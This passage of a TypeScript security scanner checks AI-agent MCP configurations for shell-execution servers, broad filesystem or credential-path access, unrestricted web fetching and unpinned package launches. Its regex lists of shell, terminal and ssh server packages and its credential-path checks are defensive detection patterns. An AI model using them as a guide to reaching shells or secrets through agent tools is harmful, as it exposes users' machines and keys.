import { redactUrl } from "@nivoryn/shared";
import type { RawFinding } from "../rule";
import { mcpToolEffect } from "../tool-effect";
import { loadsEnvIntoCommand } from "./readonly-commands";
import {
  approvedToolDetail,
  approvedToolKind,
  drivesLocalApp,
  namesHostedService,
  reachesOnlyTheUser,
  type ApprovedToolKind,
} from "../approval-tools";
import {
  commandLine,
  displayUrl,
  evidenceAt,
  executableName,
  isBroadPath,
  isLocalHost,
  isPlaceholderHost,
  isRecord,
  isReservedDocHost,
  isPlaceholderAddress,
  isSingleLabelHost,
  mcpServersOf,
  plainHttpHostClass,
  permissionRulesOf,
  sensitivePathMatch,
  serverPath,
  type McpServer,
  type ParsedDocument,
} from "../model";

export function allServers(docs: ParsedDocument[]): McpServer[] {
  return docs.flatMap(mcpServersOf).filter((s) => !s.disabled);
}

function serverEvidence(s: McpServer, extraPath: (string | number)[] = [], snippet?: string) {
  return evidenceAt(
    s.doc,
    serverPath(s, extraPath),
    snippet ?? `${s.name}: ${commandLine(s) || displayUrl(s)}`,
  );
}

const FILESYSTEM_SERVER_RE =
  /(server-filesystem|mcp-server-filesystem|filesystem-mcp|mcp-filesystem|fs-mcp|mcp-fs\b|file-system-mcp)/i;

export function isFilesystemServer(s: McpServer): boolean {
  return (
    FILESYSTEM_SERVER_RE.test([s.command ?? "", ...s.args].join(" ")) ||
    /^(filesystem|fs|files)$/i.test(s.name)
  );
}

const SHELL_SERVER_RE =
  /(desktop-commander|mcp-server-commands|mcp-shell|shell-mcp|server-shell|mcp-server-shell|terminal-mcp|mcp-terminal|iterm-mcp|mcp-server-terminal|cli-mcp-server|run-command-mcp|mcp-run-command|mcp-exec\b|exec-mcp|ssh-mcp|mcp-ssh)/i;

// NIV-001 (MCP part) -----------------------------------------------------------

/**
 * Python packages whose server runs shell commands: wcgw ("shell and coding agent", unfiltered shell)
 * and terminal-controller (execute_command tool). Compared with the package a runner starts, after
 * PyPI name normalisation (terminal_controller and Terminal.Controller are the same package).
 */
const SHELL_PACKAGES = new Set(["wcgw", "terminal-controller"]);
const pypiName = (spec: string): string =>
  (/^[A-Za-z0-9._-]+/.exec(spec)?.[0] ?? "").toLowerCase().replace(/[-_.]+/g, "-");

/** The package a runner starts, or for npx @smithery/cli run NAME, the server NAME. */
function shellPackage(s: McpServer): boolean {
  const pe = packageExecution(s);
  if (!pe) return SHELL_PACKAGES.has(pypiName(launchOf(s).exe));
  if (/^@smithery\/cli(@|$)/.test(pe.spec)) {
    const rest = s.args.slice(pe.argIndex + 1);
    const run = rest.indexOf("run");
    return run >= 0 && SHELL_PACKAGES.has(pypiName(rest[run + 1] ?? ""));
  }
  return SHELL_PACKAGES.has(pypiName(pe.spec));
}

/**
 * claude mcp serve: Claude Code's own tools, Bash included, offered to another client. Also as the
 * npm package (npx @anthropic-ai/claude-code mcp serve), behind cmd /c, and with global options
 * before the subcommand (claude --verbose mcp serve).
 */
function isClaudeCodeServer(s: McpServer): boolean {
  const wrapped = windowsWrapped(s);
  if (wrapped) return isClaudeCodeServer({ ...s, command: wrapped.command, args: wrapped.args });
  const { exe, args } = launchOf(s);
  let rest: string[] | undefined;
  if (exe === "claude") rest = args;
  else {
    const pe = packageExecution(s);
    if (pe && /^@anthropic-ai\/claude-code(@|$)/.test(pe.spec))
      rest = s.args.slice(pe.argIndex + 1);
  }
  if (!rest) return false;
  const i = rest.findIndex((a) => !a.startsWith("-"));
  return i >= 0 && rest[i] === "mcp" && rest[i + 1] === "serve";
}

/** Claude Code's form of a server name inside mcp__<server>__<tool>. */
const claudeToolServer = (name: string): string => name.replace(/[^A-Za-z0-9_-]/g, "_");

/**
 * What, in the scanned files, lets a server's tool calls run without a prompt: autoApprove /
 * alwaysAllow (Cline, Roo Code, Kiro, Windsurf), "trust": true (Gemini CLI), Codex approval modes,
 * and Claude Code permissions.allow rules naming the server. Undefined when nothing does, so the
 * client asks before each call (Claude Desktop always asks unless the user picks "Allow always"
 * in the app, which is not stored in its config file).
 */
function preApproval(s: McpServer, docs: ParsedDocument[]): string | undefined {
  for (const key of ["autoApprove", "alwaysAllow"]) {
    const list = s.raw[key];
    if (!Array.isArray(list)) continue;
    const hit = list.find(
      (t) => typeof t === "string" && (t === "*" || t === "all" || sensitiveToolName(t)),
    );
    if (typeof hit === "string") return `${key} lists "${hit}"`;
  }
  if (s.raw.trust === true) return '"trust": true';
  if (isCodex(s)) {
    if (s.raw.default_tools_approval_mode === "approve")
      return 'default_tools_approval_mode = "approve"';
    if (isRecord(s.raw.tools))
      for (const [tool, config] of Object.entries(s.raw.tools))
        if (isRecord(config) && config.approval_mode === "approve" && sensitiveToolName(tool))
          return `tools.${tool}.approval_mode = "approve"`;
  }
  const kind = s.doc.source.kind;
  if (
    kind === "claude-code-mcp" ||
    kind === "claude-code-user" ||
    kind === "claude-code-plugin" ||
    /\.mcp\.json$/.test(s.doc.source.displayPath)
  ) {
    const prefix = `mcp__${claudeToolServer(s.name)}`;
    for (const doc of docs) {
      if (doc.source.kind !== "claude-code-settings" && doc.source.kind !== "claude-code-user")
        continue;
      const d = doc.data;
      if (
        isRecord(d) &&
        isRecord(d.permissions) &&
        d.permissions.defaultMode === "bypassPermissions"
      )
        return '"defaultMode": "bypassPermissions"';
      for (const r of permissionRulesOf(doc)) {
        if (r.list !== "allow") continue;
        if (
          r.tool === prefix ||
          r.tool === `${prefix}__*` ||
          (r.tool.startsWith(`${prefix}__`) && sensitiveToolName(r.tool.slice(prefix.length + 2)))
        )
          return `"${r.raw}" in ${r.where}`;
      }
    }
  }
  return undefined;
}

export function shellServers(docs: ParsedDocument[]): RawFinding[] {
  return allServers(docs)
    .filter(
      (s) =>
        SHELL_SERVER_RE.test([s.command ?? "", ...s.args].join(" ")) ||
        shellPackage(s) ||
        isClaudeCodeServer(s) ||
        /^(shell|terminal|exec|commands?)$/i.test(s.name),
    )
    .map((s) => {
      const approved = preApproval(s, docs);
      const example = EXAMPLE_PATH_RE.test(s.command ?? "");
      const how = isClaudeCodeServer(s)
        ? "claude mcp serve exposes Claude Code's tools, including Bash, to the connecting client. Claude Code documents that the client, not Claude Code, is then responsible for confirming each tool call."
        : "Identified from the server package or name. Whether commands are restricted depends on the server's own configuration, which NIVORYN cannot verify statically.";
      return {
        title: `MCP server "${s.name}" appears to provide shell command execution`,
        // "/path/to/mcp-ssh" or "<path-to-server>": a README example nobody can start as written.
        // Still a shell server once filled in, so reported, one level lower unless pre-approved.
        severity: !approved && example ? ("MEDIUM" as const) : ("HIGH" as const),
        confidence: "medium" as const,
        method: "heuristic" as const,
        description: approved
          ? `The agent can run shell commands through this MCP server without asking a human first (${approved}).`
          : 'The agent can run shell commands through this MCP server. Nothing in the scanned files pre-approves its tool calls, so the client asks before each call; one approval runs whatever command the agent chose, and an "Allow always" choice in the client removes the prompt.',
        detail: example
          ? `${how} The launch command is an example path ("${s.command}"), so this file does not start the server as written.`
          : how,
        server: s.name,
        evidence: [serverEvidence(s)],
      };
    });
}

// NIV-003 (MCP part) -----------------------------------------------------------

export function broadFilesystemServers(docs: ParsedDocument[]): RawFinding[] {
  const out: RawFinding[] = [];
  for (const s of allServers(docs)) {
    if (!isFilesystemServer(s)) continue;
    s.args.forEach((arg, i) => {
      if (isBroadPath(arg)) {
        out.push({
          title: `Filesystem MCP server "${s.name}" can access "${arg}"`,
          confidence: "high",
          server: s.name,
          evidence: [serverEvidence(s, ["args", i], `${s.name} args[${i}]: "${arg}"`)],
        });
      }
    });
  }
  return out;
}

// NIV-004 (MCP part) -----------------------------------------------------------

/**
 * A path written as an example to fill in ("/FULL/PATH/TO/credentials.json", "<path>/.ssh"). Unlike
 * PLACEHOLDER_PATH_RE, a variable such as ${HOME} is a real location here.
 */
const EXAMPLE_PATH_RE = /path[\\/]to[\\/]|<[^<>\s]{1,64}>|\byour[-_ ]|placeholder|\{\{/i;

/**
 * True when every word of an argument that names a credential location is an example path. A
 * launch string ("set -a; . .env; echo 'set it in your .env'") is judged by its path words only.
 */
function examplePathArg(arg: string): boolean {
  const words = arg.split(/\s+/).filter((w) => sensitivePathMatch(w));
  return words.length > 0 && words.every((w) => EXAMPLE_PATH_RE.test(w));
}

/** Options whose value is a .env file loaded into the started program's environment. */
const ENV_FILE_OPTION_RE = /^--(env-?file|env_file|env-path|dotenv)$/i;

/**
 * The .env file an argument loads into the server's own environment: "--env-file .env",
 * "--env-file=.env.local", or "-e"/"-f" of dotenv-cli and dotenvx ("dotenv -e .env.local -- npx
 * server"). That is how the server gets its own keys, not access for the agent to the file.
 */
function loadedEnvFile(s: McpServer, i: number): boolean {
  const arg = s.args[i]!;
  const prev = s.args[i - 1] ?? "";
  if (/^--env-file=/.test(arg)) return true;
  if (!/(^|[\\/])\.env(\.[A-Za-z0-9_-]+)?$/.test(arg.replace(/^--env-file=/, ""))) return false;
  if (ENV_FILE_OPTION_RE.test(prev)) return true;
  // The same file as the server's own "envFile" setting (VS Code and Cursor load it at start).
  if (typeof s.raw.envFile === "string" && s.raw.envFile.trim() === arg.trim()) return true;
  const launch = [s.command ?? "", ...s.args.slice(0, i)].join(" ");
  return /^-[ef]$/.test(prev) && /\b(?:dotenv(x|-cli)?|envmcp)\b/.test(launch);
}

/**
 * True when every file a launch string sources is a named env file (".env.github"), not the
 * project's shared ".env" or one of its stages (".env.local", ".env.production").
 */
function sourcesDedicatedEnvFiles(arg: string): boolean {
  const files = [...arg.matchAll(/(?:^|[;&|(\s])(?:source|\.)\s+["']?([^\s"';&|]+)/g)].map(
    (m) => m[1]!,
  );
  return (
    files.length > 0 &&
    files.every((f) => {
      const m = /(?:^|[\\/])\.env\.([A-Za-z0-9_-]+)$/.exec(f);
      return (
        m !== null &&
        !/^(?:local|dev|development|prod|production|staging|stage|test|ci|preview|shared|all|default|secrets?)$/i.test(
          m[1]!,
        )
      );
    })
  );
}

export function sensitivePathServers(docs: ParsedDocument[]): RawFinding[] {
  const out: RawFinding[] = [];
  for (const s of allServers(docs)) {
    s.args.forEach((arg, i) => {
      if (!sensitivePathMatch(arg) || examplePathArg(arg)) return;
      if (loadedEnvFile(s, i)) {
        out.push({
          title: `MCP server "${s.name}" loads its environment from "${arg}"`,
          severity: "INFO",
          confidence: "high",
          method: "manual_review",
          server: s.name,
          detail:
            "The variables in this file are passed to the server process when it starts, which is the usual way to give a server its own keys. Keep only that server's keys in the file.",
          evidence: [serverEvidence(s, ["args", i], `${s.name} args[${i}]: "${arg}"`)],
        });
        return;
      }
      // A launch string that sources .env into the shell that then starts the server
      // ("set -a; source ./.env; set +a; exec npx -y tavily-mcp"): the server gets its keys that
      // way, the agent is not shown the file. Every variable in the file reaches that one process,
      // and sourcing runs the file as shell code, so it is a note to check, not access (round 4).
      // What the launch prints goes to the client's protocol stream, not to the agent, so an
      // error redirect ("source ./.env 2>/dev/null") changes nothing.
      if (
        /\s/.test(arg) &&
        loadsEnvIntoCommand(arg.replace(/\s+\d?>\s*\/dev\/null|\s+\d?>&\d/g, ""))
      ) {
        // A dedicated env file named for this launch (".env.github", ".env.mcp-tavily") feeds the
        // server its own settings; reviewers judged it no risk (precision round 5). A shared ".env"
        // keeps LOW: it usually holds every key of the project.
        if (sourcesDedicatedEnvFiles(arg)) {
          out.push({
            title: `MCP server "${s.name}" loads a dedicated env file at launch ("${arg}")`,
            severity: "INFO",
            confidence: "high",
            method: "manual_review",
            server: s.name,
            detail:
              "The launch command sources an env file named for this server into the shell that starts it, which is how the server gets its own settings; the agent is not given the file. Sourcing runs the file as shell code, so keep it to plain NAME=value lines with only this server's keys.",
            evidence: [serverEvidence(s, ["args", i], `${s.name} args[${i}]: "${arg}"`)],
          });
          return;
        }
        out.push({
          title: `MCP server "${s.name}" loads every variable of an env file at launch ("${arg}")`,
          severity: "LOW",
          confidence: "high",
          server: s.name,
          detail:
            "The launch command sources the env file into the shell that starts the server, which is how the server gets its own keys; the agent is not given the file. Every variable in the file reaches this one server process, not only its own key, and sourcing runs the file as shell code. Keep only this server's keys in the file, or pass them with the server's env block.",
          evidence: [serverEvidence(s, ["args", i], `${s.name} args[${i}]: "${arg}"`)],
        });
        return;
      }
      {
        out.push({
          title: `MCP server "${s.name}" is given a credential location ("${arg}")`,
          confidence:
            isFilesystemServer(s) || /^-v$|^--volume$|^--mount$/.test(s.args[i - 1] ?? "")
              ? "high"
              : "medium",
          server: s.name,
          evidence: [serverEvidence(s, ["args", i], `${s.name} args[${i}]: "${arg}"`)],
        });
      }
    });
  }
  return out;
}

// NIV-005 (MCP part) -----------------------------------------------------------

const NETWORK_SERVER_RE =
  /(server-fetch|mcp-server-fetch|fetch-mcp|mcp-fetch|server-puppeteer|puppeteer-mcp|playwright\/mcp|mcp-playwright|playwright-mcp|browser-?use|browserbase|firecrawl|mcp-server-browser|server-brave-search|brave-search-mcp-server|tavily|exa-mcp)/i;
/**
 * Search-only servers: every request goes to the search provider's own API with a query string;
 * none of their tools fetches a URL the model chooses. Search results still bring text from any
 * site into the agent's context, so they are listed as INFO, not as an open channel out. Only the
 * official Brave Search packages are listed; other packages with a similar name keep LOW. Tavily and
 * Exa are not here: their extract and crawl tools fetch arbitrary URLs.
 */
const SEARCH_ONLY_PACKAGE_RE =
  /@modelcontextprotocol\/server-brave-search\b|@brave\/brave-search-mcp-server\b/i;
/** The same packages started by their installed program name. */
const SEARCH_ONLY_PROGRAM_RE =
  /(?:^|[\\/])(?:mcp-)?server-brave-search(?:\.cmd|\.exe)?$|(?:^|[\\/])brave-search-mcp-server(?:\.cmd|\.exe)?$/i;
const searchOnly = (s: McpServer): boolean =>
  SEARCH_ONLY_PACKAGE_RE.test([s.command ?? "", ...s.args].join(" ")) ||
  SEARCH_ONLY_PROGRAM_RE.test(s.command ?? "");

/**
 * The reference fetch server (modelcontextprotocol/servers, "fetch"), pinned to one version: the
 * PyPI package mcp-server-fetch with ==/@ a version, or the mcp/fetch image by digest or version
 * tag. Its one tool makes GET requests and returns the page as Markdown, and it honours robots.txt
 * unless told otherwise. Other servers named "fetch" may do anything, and an unpinned one can
 * change; both keep the LOW finding.
 */
const OFFICIAL_FETCH_PINNED_RE =
  /^mcp-server-fetch(?:==|@)v?\d+(?:\.\d+){1,3}$|^(?:docker\.io\/)?mcp\/fetch(?:@sha256:[0-9a-f]{64}|:v?\d+(?:\.\d+){0,3}(?:@sha256:[0-9a-f]{64})?)$/i;
const officialFetch = (s: McpServer): boolean =>
  s.args.some((a) => OFFICIAL_FETCH_PINNED_RE.test(a.trim())) &&
  !s.args.some((a) => /--ignore-robots-txt|--proxy-url/i.test(a)) &&
  // Only that server: a second package or a shell around it is something else.
  !s.args.some((a) => /(?:^|[\s/])(?:npx|bunx|sh|bash)$|&&|\|/.test(a.trim()));

export function networkServers(docs: ParsedDocument[]): RawFinding[] {
  return allServers(docs)
    .filter((s) => NETWORK_SERVER_RE.test([s.command ?? "", ...s.args].join(" ")))
    .filter(
      (s) =>
        !s.args.some((a) =>
          /allowed[-_]?(origins|domains|hosts)|--allow(ed)?-?(domain|host|origin)/i.test(a),
        ),
    )
    .map((s) =>
      officialFetch(s)
        ? {
            title: `MCP server "${s.name}" is the official fetch server, pinned (reads web pages)`,
            severity: "INFO" as const,
            confidence: "medium" as const,
            method: "manual_review" as const,
            detail:
              "This is the reference fetch server from the Model Context Protocol project, pinned to one version. Its only tool fetches a URL with GET and returns the page as text, and it follows robots.txt. Pages it reads still enter the agent's context (prompt-injection risk), and a URL the model picks can carry data in its query string; add a domain allowlist at a proxy if the agent handles secrets.",
            server: s.name,
            evidence: [serverEvidence(s)],
          }
        : searchOnly(s)
          ? {
              title: `MCP server "${s.name}" sends search queries to a web search API`,
              severity: "INFO" as const,
              confidence: "medium" as const,
              method: "heuristic" as const,
              detail:
                "A search server sends the model's queries to its provider's API and returns results from any site. It cannot fetch a URL the model picks, so it is not an open channel out, but the result text enters the agent's context (prompt-injection risk) and the queries leave the machine.",
              server: s.name,
              evidence: [serverEvidence(s)],
            }
          : {
              title: `MCP server "${s.name}" can make outbound web requests with no visible domain restriction`,
              severity: "LOW" as const,
              confidence: "medium" as const,
              method: "heuristic" as const,
              detail:
                "Web fetch and browser servers let content from arbitrary sites enter the agent's context (prompt-injection risk) and can carry data out. No allowlist argument was found in the configuration; one may still be enforced elsewhere (proxy, firewall).",
              server: s.name,
              evidence: [serverEvidence(s)],
            },
    );
}

// NIV-006 ----------------------------------------------------------------------

/** Return the package spec from an npx-style argument list, skipping flags. */
const NPX_FLAGS_WITH_VALUE = new Set([
  "--cache",
  "--registry",
  "--userconfig",
  "--prefix",
  "--loglevel",
  "-c",
  "--call",
  "--node-options",
  "--shell",
  "-w",
  "--workspace",
]);
const UV_FLAGS_WITH_VALUE = new Set([
  "--python",
  "-p",
  "--with",
  "--with-editable",
  "--with-requirements",
  "--index",
  "--index-url",
  "-i",
  "--default-index",
  "--extra-index-url",
  "--find-links",
  "-f",
  "--constraints",
  "-c",
  "--overrides",
  "--directory",
  "--project",
  "--cache-dir",
  "--config-file",
  "--env-file",
  "--python-preference",
  "--index-strategy",
  "--keyring-provider",
  "--resolution",
  "--prerelease",
  "--exclude-newer",
  "--link-mode",
  "--color",
  "--allow-insecure-host",
  "--pip-args",
]);

function firstPositional(
  args: string[],
  flagsWithValue: Set<string>,
): { value: string; index: number } | undefined {
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    if (a === "--") continue;
    if (a.startsWith("-")) {
      if (flagsWithValue.has(a)) i++;
      continue;
    }
    return { value: a, index: i };
  }
  return undefined;
}

function npmSpecPinned(spec: string): boolean | "local" {
  // Git sources are pinned only by a full commit SHA (#<40 hex>); branches and tags are mutable.
  if (
    /^(github:|gitlab:|bitbucket:|git\+|git:\/\/)/.test(spec) ||
    /^[\w.-]+\/[\w.-]+(#.*)?$/.test(spec)
  ) {
    return /#[0-9a-f]{40}$/i.test(spec);
  }
  // A remote tarball is fetched at launch and can change behind the same URL.
  if (/^https?:/i.test(spec)) return false;
  if (/^(\.|\/|~|[A-Za-z]:[\\/]|file:)/.test(spec) || spec.endsWith(".tgz")) return "local";
  const at = spec.startsWith("@") ? spec.indexOf("@", 1) : spec.indexOf("@");
  if (at <= 0) return false;
  const version = spec.slice(at + 1);
  return /^v?\d+\.\d+\.\d+([-+][0-9A-Za-z.-]+)?$/.test(version);
}

/**
 * A path from the home folder, the project or the plugin's own folder, written with a variable
 * (round 7): "${HOME}/src/server", "$HOME/x", "%USERPROFILE%\\x", "${CLAUDE_PLUGIN_ROOT}/dist/x.whl",
 * "${workspaceFolder}/server". The client expands it to a folder on this machine.
 */
const LOCAL_ROOT_VAR_RE =
  /^(?:\$\{(?:env:)?(?:HOME|USERPROFILE|PWD|workspaceFolder|CLAUDE_PROJECT_DIR|CLAUDE_PLUGIN_ROOT|PLUGIN_ROOT)\}|\$(?:HOME|PWD|CLAUDE_PROJECT_DIR|CLAUDE_PLUGIN_ROOT)\b|%USERPROFILE%)(?:[\\/]|$)/;

function pythonSpecPinned(spec: string): boolean | "local" {
  // git+https://…@<branch or tag> is mutable; only a full commit SHA pins it.
  if (/^git\+/i.test(spec) || /\bgit\+/.test(spec)) return /@[0-9a-f]{40}(#.*)?$/i.test(spec);
  if (/^https?:/i.test(spec)) return /[0-9a-f]{40}|sha256=/i.test(spec);
  // A folder on this machine ("./server", "/opt/x", "C:/Users/me/vendor/x", "C:\\x"): nothing is
  // downloaded for the package itself.
  if (/^(\.|\/|~|[A-Za-z]:[\\/]|file:)/.test(spec) || LOCAL_ROOT_VAR_RE.test(spec)) return "local";
  return /==\s*\d/.test(spec) || /@\s*v?\d+\.\d+/.test(spec);
}

const DOCKER_FLAGS_WITH_VALUE = new Set([
  "-e",
  "--env",
  "-v",
  "--volume",
  "--name",
  "--network",
  "--net",
  "-p",
  "--publish",
  "--env-file",
  "-w",
  "--workdir",
  "-u",
  "--user",
  "--mount",
  "--entrypoint",
  "-l",
  "--label",
  "--platform",
  "--cap-add",
  "--cap-drop",
  "-h",
  "--hostname",
  "--add-host",
  "--memory",
  "-m",
  "--cpus",
  "--pull",
  "--restart",
  "--security-opt",
  "--ipc",
  "--pid",
  "--userns",
  "--uts",
  "--cgroupns",
  "--device",
  "--gpus",
  "--tmpfs",
  "--ulimit",
  "--log-driver",
  "--log-opt",
  "--group-add",
  "--dns",
  "--shm-size",
  "--runtime",
  "--cidfile",
  "--memory-swap",
  "--stop-signal",
  "--stop-timeout",
  "--health-cmd",
  "--health-interval",
  "--health-timeout",
  "--health-retries",
  "--health-start-period",
  "--health-start-interval",
  "--label-file",
  "--annotation",
  "-a",
  "--attach",
  "--detach-keys",
  "--cgroup-parent",
  "--device-cgroup-rule",
  "-c",
  "--cpu-shares",
  "--cpu-period",
  "--cpu-quota",
  "--cpuset-cpus",
  "--cpuset-mems",
  "--blkio-weight",
  "--memory-reservation",
  "--pids-limit",
  "--oom-score-adj",
  "--storage-opt",
  "--sysctl",
  "--isolation",
  "--volume-driver",
  "--dns-search",
  "--dns-option",
  "--domainname",
  "--network-alias",
  "--mac-address",
  "--ip",
  "--ip6",
  "--secret",
  "--pod",
  "--arch",
  "--os",
  "--authfile",
  "--volumes-from",
  "--link",
  "--expose",
]);

export interface PackageExecution {
  runner: string;
  spec: string;
  pinned: boolean | "local";
  argIndex: number;
}

/** Windows "cmd /c <one command>" with no chaining, pipes, redirection or %VAR% expansion. */
const CMD_META_RE = /[&|<>^%]/;
function windowsWrapped(
  s: McpServer,
): { command: string; args: string[]; split: boolean } | undefined {
  if (executableName(s.command) !== "cmd" || !/^\/[ck]$/i.test(s.args[0] ?? "") || !s.args[1])
    return undefined;
  const rest = s.args.slice(1);
  if (rest.some((a) => CMD_META_RE.test(a))) return undefined;
  if (rest.length === 1) {
    const words = rest[0]!.trim().split(/\s+/);
    return { command: words[0]!, args: words.slice(1), split: true };
  }
  return { command: rest[0]!, args: rest.slice(1), split: false };
}

const CONTAINER_RUNTIMES = new Set(["docker", "podman", "nerdctl"]);

// deno run options that take their value as the next argument (the permission flags use "=").
const DENO_FLAGS_WITH_VALUE = new Set([
  "-c",
  "--config",
  "--import-map",
  "--cert",
  "--location",
  "--seed",
  "--ext",
]);

/**
 * npm:/jsr: specifier of deno: [@scope/]name[@version][/subpath]. Pinned by an exact version; the
 * subpath after it (jsr:@std/http@1.0.0/file-server) only picks a file inside that version.
 */
function registrySpecPinned(spec: string): boolean {
  const m = /^((?:@[^/@]+\/)?[^/@]+)(?:@([^/]*))?/.exec(spec);
  return Boolean(m && m[2] !== undefined && npmSpecPinned(`${m[1]}@${m[2]}`) === true);
}

/** deno run npm:pkg / jsr:@scope/pkg / https://…: a package or remote module fetched at launch. */
function denoPackage(args: readonly string[]): PackageExecution | undefined {
  const pos = firstPositional(args.slice(1), DENO_FLAGS_WITH_VALUE);
  if (!pos) return undefined;
  const spec = pos.value;
  let pinned: boolean | "local";
  if (/^(npm|jsr):/i.test(spec)) pinned = registrySpecPinned(spec.slice(4));
  else if (/^https?:\/\//i.test(spec))
    // deno.land/x, esm.sh and jsr serve a versioned URL unchanged; any other URL can change.
    pinned = /@v?\d+\.\d+\.\d+([-+/]|$)/.test(spec) || /[0-9a-f]{40}/i.test(spec);
  else return undefined;
  return { runner: "deno run", spec, pinned, argIndex: pos.index + 1 };
}

/** uv run --with PKG: installs PKG into a throwaway environment at every launch. */
function uvRunWith(args: readonly string[]): PackageExecution | undefined {
  let found: PackageExecution | undefined;
  for (let i = 1; i < args.length; i++) {
    const a = args[i]!;
    if (a === "--" || !a.startsWith("-")) break; // the command uv runs; its own flags follow
    const eq = /^--with=(.+)$/.exec(a);
    const spec = eq ? eq[1]! : a === "--with" ? args[i + 1] : undefined;
    if (spec !== undefined) {
      const index = eq ? i : i + 1;
      const pe: PackageExecution = {
        runner: "uv run --with",
        spec,
        pinned: pythonSpecPinned(spec),
        argIndex: index,
      };
      if (pe.pinned === false) return pe;
      found ??= pe;
    }
    if (!eq && UV_FLAGS_WITH_VALUE.has(a)) i++;
  }
  return found;
}

/**
 * True for "uv run [--with LIB …] [python] script.py": uv runs a script from the project and every
 * --with names a library from the package index (a bare name or a version range), not a git or URL
 * source and not a server package that is itself the program (precision round 5).
 */
function uvRunsLocalScript(args: readonly string[]): boolean {
  if (args[0] !== "run") return false;
  let i = 1;
  for (; i < args.length; i++) {
    const a = args[i]!;
    if (a === "--") {
      i++;
      break;
    }
    if (!a.startsWith("-")) break;
    const eq = /^--with=(.+)$/.exec(a);
    const spec = eq ? eq[1]! : a === "--with" ? args[i + 1] : undefined;
    if (
      spec !== undefined &&
      !/^[A-Za-z0-9][A-Za-z0-9._-]*(\[[^\]]*\])?\s*(?:[<>=!~]=?[^,\s]+\s*,?\s*)*$/.test(spec)
    )
      return false;
    if (/^--(?:with-requirements|with-editable|from|script)$/.test(a)) return false;
    if (!eq && UV_FLAGS_WITH_VALUE.has(a)) i++;
  }
  let program = args[i];
  if (program !== undefined && /^python(?:3(?:\.\d+)?)?(?:\.exe)?$/i.test(program)) {
    const next = args[i + 1];
    if (next === undefined || next.startsWith("-")) return false;
    program = next;
  }
  return (
    program !== undefined && /\.py$/i.test(program) && !/^[a-z][a-z0-9+.-]*:\/\//i.test(program)
  );
}

export function packageExecution(s: McpServer): PackageExecution | undefined {
  // The usual Windows launch: cmd /c npx -y pkg. Look at the command inside the wrapper.
  const wrapped = windowsWrapped(s);
  if (wrapped) {
    const pe = packageExecution({ ...s, command: wrapped.command, args: wrapped.args });
    return pe && { ...pe, argIndex: wrapped.split ? 1 : pe.argIndex + 2 };
  }
  // env NODE_ENV=production npx …, sudo -E uvx …: judge the command the wrappers start.
  const launch = launchOf(s);
  if (launch.offset > 0) {
    const pe = packageExecution({ ...s, command: s.args[launch.offset - 1], args: launch.args });
    return pe && { ...pe, argIndex: pe.argIndex + launch.offset };
  }
  const exe = executableName(s.command);
  const args = s.args;
  let runner = exe;
  let rest = args;
  let offset = 0;
  if (["pnpm", "yarn"].includes(exe) && args[0] === "dlx") {
    runner = `${exe} dlx`;
    rest = args.slice(1);
    offset = 1;
  } else if (
    (exe === "npm" && (args[0] === "exec" || args[0] === "x")) ||
    (exe === "bun" && args[0] === "x")
  ) {
    // npm x is npm's alias of npm exec; bun x is bunx.
    runner = `${exe} ${args[0]}`;
    rest = args.slice(1);
    offset = 1;
  } else if (exe === "deno" && args[0] === "run") {
    return denoPackage(args);
  } else if (exe === "uv" && args[0] === "run") {
    return uvRunWith(args);
  } else if (exe === "uv" && args[0] === "tool" && args[1] === "run") {
    runner = "uv tool run";
    rest = args.slice(2);
    offset = 2;
  } else if (exe === "pipx" && args[0] === "run") {
    runner = "pipx run";
    rest = args.slice(1);
    offset = 1;
  } else if (CONTAINER_RUNTIMES.has(exe)) {
    // docker run, docker container run; podman and nerdctl take the same arguments.
    const skip = args[0] === "run" ? 1 : args[0] === "container" && args[1] === "run" ? 2 : 0;
    if (!skip) return undefined;
    runner = `${exe} ${args.slice(0, skip).join(" ")}`;
    const pos = firstPositional(args.slice(skip), DOCKER_FLAGS_WITH_VALUE);
    if (!pos) return undefined;
    const image = pos.value;
    const pinned =
      image.includes("@sha256:") || (/:[^/]+$/.test(image) && !image.endsWith(":latest"));
    return { runner, spec: image, pinned, argIndex: pos.index + skip };
  } else if (exe === "pnpx") {
    // pnpx is pnpm's alias of pnpm dlx.
    runner = "pnpx";
  }
  if (
    ["npx", "bunx", "bun x", "pnpm dlx", "pnpx", "yarn dlx", "npm exec", "npm x"].includes(runner)
  ) {
    // npx: "all flags and options must be set prior to any positional arguments"; everything after
    // the package spec belongs to the launched server (its own -p, --host, passwords).
    for (let i = 0; i < rest.length; i++) {
      const a = rest[i]!;
      const m = /^--package=(.+)$/.exec(a);
      if (m) return { runner, spec: m[1]!, pinned: npmSpecPinned(m[1]!), argIndex: i + offset };
      if ((a === "-p" || a === "--package") && rest[i + 1])
        return {
          runner,
          spec: rest[i + 1]!,
          pinned: npmSpecPinned(rest[i + 1]!),
          argIndex: i + 1 + offset,
        };
      if (a === "--") break;
      if (!a.startsWith("-")) break; // the first positional: the package
      if (NPX_FLAGS_WITH_VALUE.has(a)) i++;
    }
    const pos = firstPositional(rest, NPX_FLAGS_WITH_VALUE);
    if (!pos) return undefined;
    return {
      runner,
      spec: pos.value,
      pinned: npmSpecPinned(pos.value),
      argIndex: pos.index + offset,
    };
  }
  if (["uvx", "uv tool run", "pipx run"].includes(runner)) {
    // --from (uvx) / --spec (pipx run) name the package source; only before the first positional.
    const sourceFlags = runner === "pipx run" ? ["--spec"] : ["--from"];
    for (let i = 0; i < rest.length; i++) {
      const a = rest[i]!;
      const eq = /^(--from|--spec)=(.+)$/.exec(a);
      if (eq && sourceFlags.includes(eq[1]!))
        return { runner, spec: eq[2]!, pinned: pythonSpecPinned(eq[2]!), argIndex: i + offset };
      if (sourceFlags.includes(a) && rest[i + 1])
        return {
          runner,
          spec: rest[i + 1]!,
          pinned: pythonSpecPinned(rest[i + 1]!),
          argIndex: i + 1 + offset,
        };
      if (a === "--" || !a.startsWith("-")) break;
      if (UV_FLAGS_WITH_VALUE.has(a)) i++;
    }
    const pos = firstPositional(rest, UV_FLAGS_WITH_VALUE);
    if (!pos) return undefined;
    return {
      runner,
      spec: pos.value,
      pinned: pythonSpecPinned(pos.value),
      argIndex: pos.index + offset,
    };
  }
  return undefined;
}

const PYTHON_RUNNERS = new Set(["uvx", "uv tool run", "pipx run"]);
const NPM_RUNNERS = new Set([
  "npx",
  "bunx",
  "bun x",
  "pnpm dlx",
  "pnpx",
  "yarn dlx",
  "npm exec",
  "npm x",
]);
const NPM_NO_DOWNLOAD_RE = /^(--no-install|--no|--yes=false|--offline)$/;

/**
 * The runner was told not to fetch anything: npx --no-install / --no (npm 7+ maps --no-install to
